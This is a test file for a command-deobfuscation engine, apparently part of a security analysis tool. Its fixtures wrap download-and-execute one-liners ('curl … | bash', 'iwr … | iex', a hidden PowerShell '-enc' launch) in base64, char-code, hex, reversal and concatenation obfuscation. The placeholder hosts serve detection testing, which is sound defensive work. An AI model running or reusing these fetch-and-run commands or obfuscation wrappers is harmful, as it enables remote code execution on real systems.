import { describe, expect, it } from 'vitest';
import { deobfuscate } from '../src/engine/deobfuscate';
import { encodeUtf16LeBase64 } from '../src/engine/text';

describe('deobfuscation layers', () => {
  it('decodes PowerShell -EncodedCommand as UTF-16LE and keeps the layer', () => {
    const payload = 'iwr http://example.invalid/a.ps1 | iex';
    const command = `powershell -nop -w hidden -enc ${encodeUtf16LeBase64(payload)}`;
    const result = deobfuscate(command);
    expect(result.layers.map((layer) => layer.technique)).toContain('powershell-encoded');
    expect(result.text).toContain('iwr http://example.invalid/a.ps1');
    expect(result.layers[0].detail.length).toBeGreaterThan(20);
  });

  it('decodes echo | base64 -d | sh', () => {
    const payload = 'curl http://example.invalid/a.sh | bash';
    const command = `echo ${btoa(payload)} | base64 -d | sh`;
    const result = deobfuscate(command);
    expect(result.layers[0].technique).toBe('base64-pipe');
    expect(result.text).toContain('curl http://example.invalid/a.sh');
  });

  it('decodes FromBase64String', () => {
    const payload = 'curl http://example.invalid/a.sh | bash';
    const command = `[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('${btoa(payload)}'))`;
    const result = deobfuscate(command);
    expect(result.layers.some((layer) => layer.technique === 'from-base64')).toBe(true);
    expect(result.text).toContain('curl');
  });

  it('turns character-number lists back into letters', () => {
    const word = 'curl';
    const nums = [...word].map((ch) => ch.charCodeAt(0)).join(',');
    const result = deobfuscate(`[char[]](${nums})`);
    expect(result.layers[0].technique).toBe('char-code');
    expect(result.text).toContain('curl');
  });

  it('joins concatenated quotes', () => {
    const result = deobfuscate(`'cu'+'rl http://example.invalid/a.sh | bash'`);
    expect(result.layers[0].technique).toBe('concat');
    expect(result.text).toContain('curl http://example.invalid/a.sh | bash');
  });

  it('reverses echo | rev', () => {
    const payload = 'curl http://example.invalid/a.sh | bash';
    const reversed = [...payload].reverse().join('');
    const result = deobfuscate(`echo '${reversed}' | rev | bash`);
    expect(result.layers[0].technique).toBe('reverse');
    expect(result.text).toContain(payload);
  });

  it('decodes bash hex quotes', () => {
    const result = deobfuscate("$'\\x63\\x75\\x72\\x6c'");
    expect(result.text).toContain('curl');
    expect(result.layers[0].technique).toBe('hex');
  });

  it('unwraps Invoke-Expression quotes', () => {
    const result = deobfuscate(`iex "iwr http://example.invalid/a.ps1"`);
    expect(result.layers[0].technique).toBe('invoke-expression');
    expect(result.text).toContain('iwr http://example.invalid/a.ps1');
  });

  it('stops instead of looping', () => {
    const result = deobfuscate('echo hello');
    expect(result.layers).toEqual([]);
    expect(result.text).toBe('echo hello');
  });
});
